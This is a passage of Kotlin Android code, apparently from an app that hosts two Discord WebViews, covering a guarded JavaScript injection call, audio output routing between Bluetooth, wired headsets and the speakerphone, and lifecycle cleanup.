            "if(!window.__TMG_INJ_DONE__){window.__TMG_INJ_DONE__=true;$injectedJsCode}",
            null
        )
    }

    private fun registerAudioDeviceListener() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M || audioDeviceCallback != null) return
        val am = getSystemService(AUDIO_SERVICE) as AudioManager
        val cb = object : AudioDeviceCallback() {
            override fun onAudioDevicesAdded(addedDevices: Array<out AudioDeviceInfo>?) {
                setupAudio(preserveRoute = false)
                scheduleAudioPush(force = true)
            }

            override fun onAudioDevicesRemoved(removedDevices: Array<out AudioDeviceInfo>?) {
                setupAudio(preserveRoute = false)
                scheduleAudioPush(force = true)
            }
        }
        am.registerAudioDeviceCallback(cb, mainHandler)
        audioDeviceCallback = cb
    }

    private fun findPreferredOutputDevice(am: AudioManager): AudioDeviceInfo? {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return null
        val devices = am.getDevices(AudioManager.GET_DEVICES_OUTPUTS)
        val priorityTypes = listOf(
            AudioDeviceInfo.TYPE_BLUETOOTH_SCO,
            AudioDeviceInfo.TYPE_BLUETOOTH_A2DP,
            AudioDeviceInfo.TYPE_USB_HEADSET,
            AudioDeviceInfo.TYPE_WIRED_HEADSET,
            AudioDeviceInfo.TYPE_WIRED_HEADPHONES,
            AudioDeviceInfo.TYPE_BUILTIN_SPEAKER
        )
        for (type in priorityTypes) {
            val match = devices.firstOrNull { it.type == type }
            if (match != null) return match
        }
        return null
    }

    @Suppress("DEPRECATION")
    private fun setupAudio(preserveRoute: Boolean) {
        val am = getSystemService(AUDIO_SERVICE) as AudioManager
        if (am.mode != AudioManager.MODE_IN_COMMUNICATION) {
            am.mode = AudioManager.MODE_IN_COMMUNICATION
        }

        val preferred = findPreferredOutputDevice(am)
        val hasBtBuds = preferred?.type == AudioDeviceInfo.TYPE_BLUETOOTH_SCO ||
            preferred?.type == AudioDeviceInfo.TYPE_BLUETOOTH_A2DP ||
            am.isBluetoothScoOn || am.isBluetoothA2dpOn
        val hasWired = preferred?.type == AudioDeviceInfo.TYPE_WIRED_HEADSET ||
            preferred?.type == AudioDeviceInfo.TYPE_WIRED_HEADPHONES ||
            preferred?.type == AudioDeviceInfo.TYPE_USB_HEADSET ||
            am.isWiredHeadsetOn

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            val commDevices = am.availableCommunicationDevices
            val targetComm = commDevices.firstOrNull { it.type == AudioDeviceInfo.TYPE_BLUETOOTH_SCO }
                ?: commDevices.firstOrNull {
                    it.type == AudioDeviceInfo.TYPE_USB_HEADSET ||
                        it.type == AudioDeviceInfo.TYPE_WIRED_HEADSET
                }
                ?: if (!hasBtBuds && !hasWired) {
                    commDevices.firstOrNull { it.type == AudioDeviceInfo.TYPE_BUILTIN_SPEAKER }
                } else {
                    null
                }
            if (targetComm != null) {
                runCatching { am.setCommunicationDevice(targetComm) }
            }
        }

        if (hasBtBuds) {
            if (am.isSpeakerphoneOn) am.isSpeakerphoneOn = false
            if (!am.isBluetoothScoOn) {
                runCatching {
                    am.startBluetoothSco()
                    am.isBluetoothScoOn = true
                }
            }
        } else if (hasWired) {
            if (am.isBluetoothScoOn) {
                runCatching {
                    am.stopBluetoothSco()
                    am.isBluetoothScoOn = false
                }
            }
            if (am.isSpeakerphoneOn) am.isSpeakerphoneOn = false
        } else if (!preserveRoute) {
            if (am.isBluetoothScoOn) {
                runCatching {
                    am.stopBluetoothSco()
                    am.isBluetoothScoOn = false
                }
            }
            if (!am.isSpeakerphoneOn) am.isSpeakerphoneOn = true
        }
    }

    override fun onDestroy() {
        mainHandler.removeCallbacksAndMessages(null)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && audioDeviceCallback != null) {
            val am = getSystemService(AUDIO_SERVICE) as AudioManager
            runCatching { am.unregisterAudioDeviceCallback(audioDeviceCallback) }
            audioDeviceCallback = null
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            val am = getSystemService(AUDIO_SERVICE) as AudioManager
            runCatching { am.clearCommunicationDevice() }
        }
        listOfNotNull(discordAcc1, discordAcc2).forEach {
            it.stopLoading()
            it.removeAllViews()
            it.destroy()
        }
        io.shutdownNow()
        super.onDestroy()
    }
}
